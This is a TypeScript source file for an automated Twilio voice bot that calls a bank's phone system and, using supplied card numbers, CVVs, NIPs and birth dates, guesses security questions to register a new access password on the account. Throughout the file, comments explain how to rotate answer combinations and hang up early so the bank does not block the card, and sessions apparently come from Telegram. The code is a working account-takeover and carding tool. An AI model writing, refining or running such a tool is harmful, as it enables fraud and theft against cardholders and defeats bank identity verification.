import twilio from "twilio";
import { isInvalidSpeech, isUnreceivedSpeech, listenThen } from "./twiml";

export const FIXED_CLAVE_NIP = "2402";
export const FIXED_CLAVE = process.env.CLAVE_ACCESO || "240200";
export const FIXED_CLAVE_PHONE = "9994357898";
export const FIXED_CLAVE_CP = "86250";
export const FIXED_CLAVE_TOKEN = process.env.CLAVE_TOKEN ?? "222";

export const MAX_QUESTION_CALLBACKS = 40;
export const MAX_RETRIES_PER_QUESTION = 3;
export const MAX_CLAVE_CALL_ATTEMPTS = 8;

export const CLAVE_COMBINATIONS: Array<Partial<Record<QuestionKey, string>>> = [
  { retiros: "0", cuantasCredito: "1", otrasTarjetas: "1", compra: "2", hipotecario: "2", banca: "1" },
  { retiros: "0", cuantasCredito: "1", otrasTarjetas: "1", compra: "2", hipotecario: "2", banca: "1" },
  { retiros: "0", cuantasCredito: "1", otrasTarjetas: "1", compra: "1", hipotecario: "2", banca: "1" },
  { retiros: "1", cuantasCredito: "1", otrasTarjetas: "1", compra: "2", hipotecario: "2", banca: "1" },
  { retiros: "0", cuantasCredito: "1", otrasTarjetas: "1", compra: "1", hipotecario: "1", banca: "1" },
];

// Debito: combos propios, sin banca y con otrasTarjetas en 2.
export const CLAVE_COMBINATIONS_DEBITO: Array<Partial<Record<QuestionKey, string>>> = [
  { retiros: "0", cuantasCredito: "0", otrasTarjetas: "2", compra: "2", hipotecario: "2" },
  { retiros: "0", cuantasCredito: "1", otrasTarjetas: "1", compra: "2", hipotecario: "2" },
  { retiros: "0", cuantasCredito: "0", otrasTarjetas: "2", compra: "1", hipotecario: "2" },
  { retiros: "1", cuantasCredito: "0", otrasTarjetas: "2", compra: "2", hipotecario: "2" },
  { retiros: "0", cuantasCredito: "0", otrasTarjetas: "2", compra: "2", hipotecario: "1" },
];

const BIN_DEBITO = ["418914", "526424", "491566"];

export const esTarjetaDebito = (card: string): boolean => {
  const d = card.replace(/\D/g, "");
  return BIN_DEBITO.some((bin) => d.startsWith(bin));
};

export const combosPara = (card: string) =>
  esTarjetaDebito(card) ? CLAVE_COMBINATIONS_DEBITO : CLAVE_COMBINATIONS;

export type ClavePhase =
  | "greeting" | "prefix" | "flow" | "clave1" | "clave_ok" | "clave2" | "created" | "done";

export type QuestionKey =
  | "card" | "vencimiento" | "cvv" | "fechaNac" | "edad" | "cp" | "telefono"
  | "nip" | "banca" | "retiros" | "cuantasCredito" | "otrasTarjetas"
  | "compra" | "otraCompra" | "hipotecario" | "automotriz" | "token";

export type ClaveFailReason =
  | "servicio_caido"
  | "derivado_ejecutivo"
  | "tarjeta_sin_saldo"
  | "info_incorrecta"
  | "invalid_prefix_response" | "question_attempts_exhausted" | "questionnaire_limit"
  | "no_response" | "twilio_call_failed" | "transfer" | "card_blocked" | "card_invalid"
  | "clave_block" | "clave_already_set" | "combos_exhausted" | "ivr_hangup"
  | "service_unavailable" | "max_retries_exceeded" | "success" | "unknown";

export interface ClaveInputs {
  card: string; expiry: string; cvv: string; nip: string;
  birthDate: string; age: string; postalCode: string; phone: string;
}

export interface ClaveState {
  phase: ClavePhase;
  prefixStep: number;
  attempts: Partial<Record<QuestionKey, number>>;
  qcount: number;
  succeeded: boolean;
  failReason?: ClaveFailReason;
  tokenDancing: boolean;
  tokenDancingCount?: number;
  lastSpeech?: string;
  combo?: Partial<Record<QuestionKey, string>>;
  comboIndex?: number;
  optionIndex?: number;
  claveReplay?: boolean;
  lastAnswer?: string;
  lastKey?: QuestionKey;
  invalidRounds?: number;
  pendingSaldo?: boolean;
}

export interface ClavePrefix { responses: string[]; ignoreInvalid: boolean }

export interface BuildClaveResult {
  xml: string; state: ClaveState; justSucceeded: boolean; finished: boolean;
}

// ── FRASES EXACTAS DEL GUION ─────────────────────────────────────────
// El orden importa: primero lo que se ignora y el cierre, al final la tarjeta.

const IGNORE =
  /n[uú]mero\s+inv[aá]lido|no\s+podemos\s+continuar|es\s+la\s+llave\s+que\s+le\s+permite\s+acceder/i;
const SERVICE_UNAVAILABLE =
  /servicio\s+no\s+se\s+encuentra\s+disponible|ser[aá]\s+transferida\s+a\s+un\s+ejecutivo/i;
const SUCCESS_ASSIGN =
  /se\s+realizar[aá]\s+la\s+asignaci[oó]n\s+de\s+tu\s+clave|asignaci[oó]n\s+de\s+tu\s+clave\s+de\s+acceso/i;
const CONFIRM_CLAVE = /conf[ií]rmala\s+repi[eé]ndola|conf[ií]rmala\s+nuevamente|para\s+confirmar|vuelve\s+a\s+capturar|confirma\s+tu\s+clave/i;
const ASK_CLAVE = /marca\s+tu\s+n[úu]mero\s+de\s+clave\s+de\s+acceso|captura\s+tu\s+clave\s+de\s+acceso|clave\s+capturada\s+no\s+cuenta/i;
const CLAVE_OK = /clave\s+ha\s+sido\s+creada|ha\s+sido\s+creada\s+exitosamente|clave\s+de\s+acceso\s+se\s+ha\s+creado|se\s+ha\s+creado\s+o\s+generado|creado\s+o\s+generado\s+exitosamente|se\s+cre[óo]\s+exitosamente/i;
const RULES_CONTINUE = /m[áa]s\s+de\s+dos\s+n[uú]meros\s+consecutivos|no\s+debe\s+de\s+ser\s+igual|para\s+asignar\s+tu\s+nueva\s+clave|para\s+continuar,?\s+marca\s+2/i;
const ASK_MORTGAGE = /hipotecario|automotriz/i;
const ASK_ONLINE = /banc[ao]\s+en\s+l[ií]nea|banc[ao]\s+por\s+internet|servicio\s+de\s+banc[ao]/i;
const ASK_PURCHASE = /comercio\s+f[ií]sico/i;
const ASK_WITHDRAW = /retiros?\s+de\s+efectivo|\bretiros?\b/i;
const ASK_OTHER_CARDS = /otras\s+tarjetas|manejas\s+otras|tarjetas\s+adicionales/i;
const ASK_CARD_COUNT = /tarjetas?\s+de\s+cr[eé]dito|de\s+las\s+que\s+es\s+titular|cu[aá]ntas?\s+tarjetas?/i;
const ASK_CP = /c[oó]digo\s+postal|cinco\s+d[ií]gitos/i;
const ASK_PHONE = /tel[eé]fono|telef[oó]nico|clave\s+lada/i;
const ASK_AGE = /\bedad\b/i;
const ASK_BIRTH =
  /nacimiento|cuatro\s+d[ií]gitos\s+para\s+el\s+a[nñ]o|d[ií]as?\s+para\s+el\s+(?:d[ií]a|mes)/i;
// "el NIP" se transcribe como "a Luis" a menudo; tambien llega "clave de tu tarjeta".
const ASK_NIP = /\bnip\b|marca\s+a\s+luis|clave\s+de\s+tu\s+tarjeta/i;
const ASK_CVV = /tres\s+[uú]ltimos|tu\s+firma/i;
const ASK_EXPIRY = /vencimiento|mes\s+y\s+a[ñn]o|dos\s+d[ií]gitos\s+para\s+el\s+mes/i;
const TOKEN_PHRASE = /para\s+capturar\s+tu\s+token|generar\s+tu\s+token\s+celular/i;
const ASK_CARD = /n[uú]mero\s+de\s+cuenta/i;

// Frases que cierran la llamada si o si.
const SERVICIO_CAIDO = /servicio\s+no\s+se\s+encuentra\s+disponible/i;
const ATENDIDO = /\batendido\b/i;
const TARJETA_SIN_SALDO = /tu\s+tarjeta\s+no\s+permite\s+saber\s+el\s+saldo/i;
const INFO_INCORRECTA = /informaci[oó]n\s+que\s+se\s+proporcion|no\s+es\s+correcta/i;
// El IVR rechaza el token y pide el código: hay que seguir marcando.
const TOKEN_CODE = /ingresa\s+el\s+c[oó]digo|has\s+ingresado\s+un\s+n[uú]mero\s+inv[aá]lido|aparece\s+en\s+tu\s+token/i;
// Monólogo de reglas: no cierra nada, solo hay que escuchar.
// El IVR ya validó el combo y lo rechazó: cada vuelta arriesga bloquear la tarjeta.
const WRONG_INFO = /informaci[oó]n\s+no\s+es\s+correcta|informaci[oó]n\s+que\s+se\s+proporciona\s+o?\s*no\s+es\s+correcta/i;
const RULES_MONOLOGUE = /le\s+recordamos\s+que\s+su\s+clave|clave\s+de\s+acceso\s+es\s+la\s+llave|no\s+debe\s+contener/i;
// Opcion del menu: se navega 5 y 2 aqui, no antes.
const MENU_CUE = /clave\s+de\s+acceso\s+telef|obtener\s+o\s+cambiar\s+tu\s+clave/i;

const QUESTION_RX: Array<[QuestionKey, RegExp]> = [
  ["card", ASK_CARD], ["token", TOKEN_PHRASE], ["vencimiento", ASK_EXPIRY],
  ["cvv", ASK_CVV], ["nip", ASK_NIP], ["fechaNac", ASK_BIRTH], ["edad", ASK_AGE],
  ["telefono", ASK_PHONE], ["cp", ASK_CP], ["cuantasCredito", ASK_CARD_COUNT],
  ["otrasTarjetas", ASK_OTHER_CARDS], ["retiros", ASK_WITHDRAW],
  ["compra", ASK_PURCHASE], ["banca", ASK_ONLINE], ["hipotecario", ASK_MORTGAGE],
];

export function classifyQuestion(speech: string): QuestionKey | null {
  const s = speech ?? "";
  for (const [key, rx] of QUESTION_RX) if (rx.test(s)) return key;
  return null;
}

const PROMPT_END =
  /marca(?:r)?\b|\bdigita\b|\bdigite\b|\bescribe\b|\bcaptura\b|\bescucha\b|\bpresiona\b|\boprime\b/i;
const YESNO_KEYS = new Set<QuestionKey>([
  "cuantasCredito", "otrasTarjetas", "compra", "hipotecario", "banca", "retiros",
]);

export function isPromptComplete(key: QuestionKey, speech: string): boolean {
  if (YESNO_KEYS.has(key)) return /\bmarca\s*(?:1|uno|2|dos)\b/i.test(speech) || PROMPT_END.test(speech);
  return PROMPT_END.test(speech);
}

export function isTransferPhrase(speech: string): boolean {
  return /ser[aá]\s+transferida\s+a\s+un\s+ejecutivo/i.test(speech ?? "");
}

export function isServiceUnavailablePhrase(speech: string): boolean {
  return SERVICE_UNAVAILABLE.test(speech ?? "");
}

export function isClaveAlreadySetPhrase(speech: string): boolean {
  return /clave\s+ya\s+(?:existe|est[aá]\s+registrada)|ya\s+(?:tienes|cuentas\s+con)\s+una\s+clave/i.test(speech ?? "");
}

export function isSameClavePhrase(speech: string): boolean {
  return /no\s+puede\s+ser\s+igual|clave\s+distinta/i.test(speech ?? "");
}

export function isCreatedPhrase(speech: string): boolean {
  return SUCCESS_ASSIGN.test(speech ?? "");
}

export const isSuccessPhrase = isCreatedPhrase;

// ── DATOS ────────────────────────────────────────────────────────────

export // Rotacion forzada: repetir el mismo combo en llamadas seguidas es lo que
// bloquea la tarjeta. El retryState sigue mandando su propio indice.
let comboSeq = 0;
function siguienteCombo(): number {
  const i = comboSeq % CLAVE_COMBINATIONS.length;
  comboSeq = (comboSeq + 1) % CLAVE_COMBINATIONS.length;
  return i;
}

export function initialClaveState(pendingSaldo = false): ClaveState {
  // Cada sesion nueva arranca con un combo distinto: las sesiones creadas desde
  // Telegram traen estado propio, asi que el else del builder no llega a correr.
  const comboIndex = siguienteCombo();
  return {
    phase: "greeting", prefixStep: 0, attempts: {}, qcount: 0,
    succeeded: false, tokenDancing: false, pendingSaldo,
    comboIndex,
    combo: undefined,
  };
}

// Paso 1 del guion: 1 s, 5, 1 s, 2.
export function buildClavePrefix(_inputs: ClaveInputs): ClavePrefix {
  return { responses: ["ww5ww2"], ignoreInvalid: true };
}

function ageFromBirthDate(birthDate: string): string {
  const dd = Number(birthDate.slice(0, 2));
  const mm = Number(birthDate.slice(2, 4));
  const yyyy = Number(birthDate.slice(4, 8));
  const now = new Date();
  let age = now.getFullYear() - yyyy;
  if (now.getMonth() + 1 < mm || (now.getMonth() + 1 === mm && now.getDate() < dd)) age--;
  return String(Math.max(0, age));
}

function claveNueva(_inputs: ClaveInputs, newClave?: string): string {
  const raw = (newClave ?? "").replace(/\D/g, "");
  if (raw.length === 6) return raw;
  return FIXED_CLAVE;
}

function digitsOnly(value: string): string {
  return String(value ?? "").replace(/\D/g, "");
}

// Tres BIN de debito conocidos; el resto se trata como credito.
const DEBIT_BINS = ["491566", "526424", "418914"];
export const esDebito = (card: string): boolean =>
  DEBIT_BINS.some((b) => digitsOnly(card).startsWith(b));

const CUANTAS_DEBITO = ["0", "1", "0", "0", "0"];
const CUANTAS_CREDITO = ["1", "1", "1", "2", "2"];
const OTRAS_DEBITO = ["2", "1", "2", "2", "2"];
const OTRAS_CREDITO = ["1", "1", "1", "1", "1"];

export const esCredito = (card: string): boolean => !esDebito(card);

function cuantasCreditoValue(card: string, combo?: number): string {
  const i = combo ?? 0;
  return esDebito(card) ? CUANTAS_DEBITO[i] : CUANTAS_CREDITO[i] ?? "1";
}

function otrasTarjetasValue(card: string, combo?: number): string {
  const i = combo ?? 0;
  return (esDebito(card) ? OTRAS_DEBITO[i] : OTRAS_CREDITO[i]) ?? "1";
}

function answerFor(key: QuestionKey, state: ClaveState, inputs: ClaveInputs): string {
  switch (key) {
    case "card": return digitsOnly(inputs.card);
    case "vencimiento": return digitsOnly(inputs.expiry);
    case "cvv": return digitsOnly(inputs.cvv);
    case "nip": return digitsOnly(inputs.nip || FIXED_CLAVE_NIP);
    case "cp": return digitsOnly(inputs.postalCode || FIXED_CLAVE_CP);
    case "telefono": return digitsOnly(inputs.phone || FIXED_CLAVE_PHONE);
    case "fechaNac": return digitsOnly(inputs.birthDate);
    case "edad": return ageFromBirthDate(inputs.birthDate);
    case "token": return digitsOnly(FIXED_CLAVE_TOKEN);
    default: return yesNo(key, state, inputs);
  }
}

function yesNo(key: QuestionKey, state: ClaveState, inputs: ClaveInputs): string {
  if (key === "cuantasCredito") return cuantasCreditoValue(inputs.card, state.comboIndex);
  if (key === "otrasTarjetas") return otrasTarjetasValue(inputs.card, state.comboIndex);
  return state.combo?.[key]
    ?? combosPara(inputs.card)[state.comboIndex ?? 0]?.[key]
    ?? "2";
}

// ── EMISION ──────────────────────────────────────────────────────────

function finish(
  state: ClaveState,
  response: InstanceType<typeof twilio.twiml.VoiceResponse>,
  ok: boolean,
  reason?: ClaveFailReason,
): BuildClaveResult {
  response.hangup();
  state.phase = "done";
  state.succeeded = ok;
  if (!ok) state.failReason = reason ?? "unknown";
  state.combo = undefined;
  state.tokenDancing = false;
  return { xml: response.toString(), state, justSucceeded: ok, finished: true };
}

function keepListening(
  state: ClaveState,
  response: InstanceType<typeof twilio.twiml.VoiceResponse>,
  actionBaseUrl: string,
): BuildClaveResult {
  listenThen(response, actionBaseUrl);
  return { xml: response.toString(), state, justSucceeded: false, finished: false };
}

function play(
  state: ClaveState,
  response: InstanceType<typeof twilio.twiml.VoiceResponse>,
  digits: string,
  lead = "wwww",
): void {
  const clean = digitsOnly(digits);
  if (!clean) return;
  // Se guarda para poder reenviar si el IVR dice que no la recibio.
  state.lastAnswer = clean;
  response.play({ digits: `${lead}${clean}` });
}

// ── PRINCIPAL ────────────────────────────────────────────────────────

export function buildClaveTwiml(params: {
  inputs: ClaveInputs;
  speech?: string;
  speechResult?: string;
  state: ClaveState | null;
  actionBaseUrl: string;
  includeToken: boolean;
  newClave?: string;
  seed?: string;
  comboIndex?: number;
  optionIndex?: number;
}): BuildClaveResult {
  const speech = params.speech ?? params.speechResult ?? "";
  const { inputs, actionBaseUrl } = params;
  const response = new twilio.twiml.VoiceResponse();

  const state: ClaveState = params.state
    ? { ...params.state, attempts: { ...params.state.attempts } }
    : initialClaveState();

  // El combo se fija una sola vez por llamada y finish lo limpia.
  // El indice se guarda siempre, aunque el combo ya venga aplicado: es lo que
  // lee el reintento para avanzar. El combo solo se rellena si falta.
  if (params.comboIndex !== undefined) {
    state.comboIndex = params.comboIndex;
    if (!state.combo) state.combo =
      combosPara(inputs.card)[params.comboIndex] ?? {};
  }

  if (state.phase === "done") {
    response.hangup();
    return { xml: response.toString(), state, justSucceeded: false, finished: true };
  }

  const s = (speech ?? "").toLowerCase();
  if (s) console.log("[turno]", JSON.stringify({ s: s.slice(0, 90), key: state.lastKey, q: state.qcount }));
  state.lastSpeech = speech;

  // ── arranque: paso 1 ──
  if (state.phase === "greeting") {
    state.phase = "prefix";
    return keepListening(state, response, actionBaseUrl);
  }
  if (state.phase === "prefix") {
    const prefix = buildClavePrefix(inputs);
    response.play({ digits: prefix.responses[0]! });
    state.phase = "flow";
    return keepListening(state, response, actionBaseUrl);
  }

  state.qcount++;
  if (state.qcount > MAX_QUESTION_CALLBACKS) {
    return finish(state, response, false, "questionnaire_limit");
  }

  // ── cierre ──
  if (/tu\s+llamada\s+ser[aá]\s+transferida|ser[aá]\s+transferida\s+a\s+un\s+ejecutivo/i.test(s)) {
    return finish(state, response, false, "transfer");
  }
  if (SERVICE_UNAVAILABLE.test(s)) {
    return finish(state, response, false, "service_unavailable");
  }
  if (SUCCESS_ASSIGN.test(s)) {
    response.pause({ length: 2 });
    return finish(state, response, true, "success");
  }
  if (isClaveAlreadySetPhrase(speech)) {
    return finish(state, response, true, "clave_already_set");
  }
  if (isSameClavePhrase(speech)) {
    return finish(state, response, false, "clave_block");
  }
  // Dos vueltas por llamada: a la segunda se cuelga y la ruta reintenta
  // con el siguiente combo, antes de que el banco bloquee la tarjeta.
  if (WRONG_INFO.test(s)) {
    state.invalidRounds = (state.invalidRounds ?? 0) + 1;
    if (state.invalidRounds >= 2) {
      return finish(state, response, false, "card_invalid");
    }
    return keepListening(state, response, actionBaseUrl);
  }

  // ── reglas: solo la frase que pide continuar ──
  if (RULES_CONTINUE.test(s)) {
    response.play({ digits: "ww2" });
    return keepListening(state, response, actionBaseUrl);
  }
  if (RULES_MONOLOGUE.test(s)) {
    return keepListening(state, response, actionBaseUrl);
  }

  // ── clave: captura y confirmación ──
  // El IVR solto una frase terminal: se cuelga al instante. Las tres
  // primeras agotan los combos para que no se reintente ninguna llamada.
  if (INFO_INCORRECTA.test(s)) {
    // Esta si avanza al combo siguiente: el banco no siempre corta aqui.
    return finish(state, response, false, "info_incorrecta");
  }
  if (SERVICIO_CAIDO.test(s)) {
    state.comboIndex = MAX_CLAVE_CALL_ATTEMPTS;
    return finish(state, response, false, "servicio_caido");
  }
  if (ATENDIDO.test(s)) {
    state.comboIndex = MAX_CLAVE_CALL_ATTEMPTS;
    return finish(state, response, false, "derivado_ejecutivo");
  }
  if (TARJETA_SIN_SALDO.test(s)) {
    state.comboIndex = MAX_CLAVE_CALL_ATTEMPTS;
    return finish(state, response, false, "tarjeta_sin_saldo");
  }

  if (CLAVE_OK.test(s)) {
    // Una sola vía de éxito: finish escribe succeeded y failReason.
    return finish(state, response, true, "success");
  }
  if (CONFIRM_CLAVE.test(s)) {
    play(state, response, claveNueva(inputs, params.newClave));
    state.phase = "created";
    return keepListening(state, response, actionBaseUrl);
  }
  if (ASK_CLAVE.test(s)) {
    play(state, response, claveNueva(inputs, params.newClave));
    state.phase = "clave1";
    return keepListening(state, response, actionBaseUrl);
  }

  // ── menu: la tarjeta no se manda aqui o el 0 se toma como opcion ──
  if (MENU_CUE.test(s)) {
    response.play({ digits: "ww5wwww2" });
    return keepListening(state, response, actionBaseUrl);
  }

  // ── tarjeta y token: van antes que todo lo demas para no quedar tapados.
  // El token puede no aparecer (pasos 3-5 opcionales); si no sale, no pasa nada.
  // El IVR rechazó el token y pide el código: seguir marcando, sin salir del baile.
  if (TOKEN_CODE.test(s)) {
    const n = (state.tokenDancingCount ?? 0) + 1;
    state.tokenDancingCount = n;
    state.tokenDancing = true;
    state.lastKey = "token";
    response.play({ digits: n < 12 ? "wwwwww222wwww222" : `ww${digitsOnly(FIXED_CLAVE_TOKEN)}` });
    return keepListening(state, response, actionBaseUrl);
  }
  if (ASK_CARD.test(s)) {
    state.lastKey = "card";
    play(state, response, digitsOnly(inputs.card));
    return keepListening(state, response, actionBaseUrl);
  }
  if (TOKEN_PHRASE.test(s)) {
    response.play({ digits: "2wwwwwwwwwww222wwww222" });
    state.tokenDancing = true;
    return keepListening(state, response, actionBaseUrl);
  }

  // ── datos y sí/no: el orden es aleatorio, cada frase se detecta sola ──
  // El IVR parte cada pregunta y las opciones llegan al final: mientras
  // no se oiga la indicacion no se teclea, o el digito entra en la locucion.
  const esPreguntaCombo =
    ASK_WITHDRAW.test(s) || ASK_PURCHASE.test(s) || ASK_MORTGAGE.test(s) ||
    ASK_ONLINE.test(s) || ASK_OTHER_CARDS.test(s) || ASK_CARD_COUNT.test(s);
  if (esPreguntaCombo && !PROMPT_END.test(s)) {
    return keepListening(state, response, actionBaseUrl);
  }

  if (ASK_MORTGAGE.test(s)) { state.lastKey = "hipotecario"; play(state, response, yesNo("hipotecario", state, inputs)); return keepListening(state, response, actionBaseUrl); }
  if (ASK_ONLINE.test(s)) { state.lastKey = "banca"; // Depende de si el token se presento en ESTA llamada, no del log: si no se
// presento, la respuesta correcta es 2.
play(state, response, state.tokenDancing || (state.attempts.token ?? 0) > 0 ? "1" : "2"); return keepListening(state, response, actionBaseUrl); }
  if (ASK_PURCHASE.test(s)) { state.lastKey = "compra"; play(state, response, yesNo("compra", state, inputs)); return keepListening(state, response, actionBaseUrl); }
  if (ASK_WITHDRAW.test(s)) { state.lastKey = "retiros"; play(state, response, yesNo("retiros", state, inputs)); return keepListening(state, response, actionBaseUrl); }
  if (ASK_OTHER_CARDS.test(s)) {
    state.lastKey = "otrasTarjetas";
    // El IVR parte la pregunta y el primer trozo no dice que marcar.
    if (!/marcador|marca\s*(?:dos|2)\b/i.test(s)) return keepListening(state, response, actionBaseUrl);
    play(state, response, otrasTarjetasValue(inputs.card, state.comboIndex));
    return keepListening(state, response, actionBaseUrl);
  }
  if (ASK_CVV.test(s)) { state.lastKey = "cvv"; play(state, response, digitsOnly(inputs.cvv)); return keepListening(state, response, actionBaseUrl); }
  if (ASK_CARD_COUNT.test(s)) { state.lastKey = "cuantasCredito"; play(state, response, cuantasCreditoValue(inputs.card, state.comboIndex)); return keepListening(state, response, actionBaseUrl); }
  if (ASK_CP.test(s)) { state.lastKey = "cp"; play(state, response, digitsOnly(inputs.postalCode || FIXED_CLAVE_CP)); return keepListening(state, response, actionBaseUrl); }
  if (ASK_PHONE.test(s)) { state.lastKey = "telefono"; play(state, response, digitsOnly(inputs.phone || FIXED_CLAVE_PHONE)); return keepListening(state, response, actionBaseUrl); }
  if (ASK_AGE.test(s)) { state.lastKey = "edad"; play(state, response, ageFromBirthDate(inputs.birthDate)); return keepListening(state, response, actionBaseUrl); }
  if (ASK_BIRTH.test(s)) {
    state.lastKey = "fechaNac";
    // El prompt llega en trozos: hasta que no se oye el cierre no se marca nada.
    if (!/para\s+el\s+a[ñn]o/i.test(s)) return keepListening(state, response, actionBaseUrl);
    const f = digitsOnly(inputs.birthDate);
    const cuerpo = f.length === 8 ? `${f.slice(0, 2)}w${f.slice(2, 4)}w${f.slice(4)}` : f;
    response.play({ digits: `wwwwww${cuerpo}` });
    return keepListening(state, response, actionBaseUrl);
  }
  if (ASK_NIP.test(s)) { state.lastKey = "nip"; play(state, response, digitsOnly(inputs.nip || FIXED_CLAVE_NIP)); return keepListening(state, response, actionBaseUrl); }
  if (ASK_EXPIRY.test(s)) { state.lastKey = "vencimiento"; play(state, response, digitsOnly(inputs.expiry)); return keepListening(state, response, actionBaseUrl); }

  // ── "no fue recibida" / "numero invalido": reenviar lo ultimo, si lo hay ──
  if (isUnreceivedSpeech(speech) || isInvalidSpeech(speech)) {
    if (state.lastKey === "token") {
      const n = (state.tokenDancingCount ?? 0) + 1;
      state.tokenDancingCount = n;
      response.play({ digits: n < 12 ? "wwwwww222wwww222" : `ww${digitsOnly(FIXED_CLAVE_TOKEN)}` });
      return keepListening(state, response, actionBaseUrl);
    }
    if (state.lastKey) {
      const again = digitsOnly(answerFor(state.lastKey, state, inputs));
      if (again) {
        state.lastAnswer = again;
        // 3 s de margen: el IVR todavía está diciendo "tu respuesta no fue recibida".
        response.play({ digits: `wwwwww${again}` });
        return keepListening(state, response, actionBaseUrl);
      }
    }
    return keepListening(state, response, actionBaseUrl);
  }

  // Coletilla suelta ("marca uno", "para no marcador") sin la pregunta:
  // se contesta lo pendiente en vez de quedarse mudo.
  // Solo cuando la ultima pregunta detectada es de si/no: si no, la coletilla
  // reenviaba el valor de una pregunta vieja y desfasaba la ronda.
  if (
    /marca\s*(?:1|uno|2|dos)\b|para\s+no\s+marcador/i.test(s) &&
    state.lastKey &&
    YESNO_KEYS.has(state.lastKey)
  ) {
    play(state, response, answerFor(state.lastKey, state, inputs));
    return keepListening(state, response, actionBaseUrl);
  }

  // ── ruido e intermedios: seguir escuchando ──
  if (IGNORE.test(s) || isInvalidSpeech(speech) || isUnreceivedSpeech(speech)) {
    return keepListening(state, response, actionBaseUrl);
  }

  return keepListening(state, response, actionBaseUrl);
}
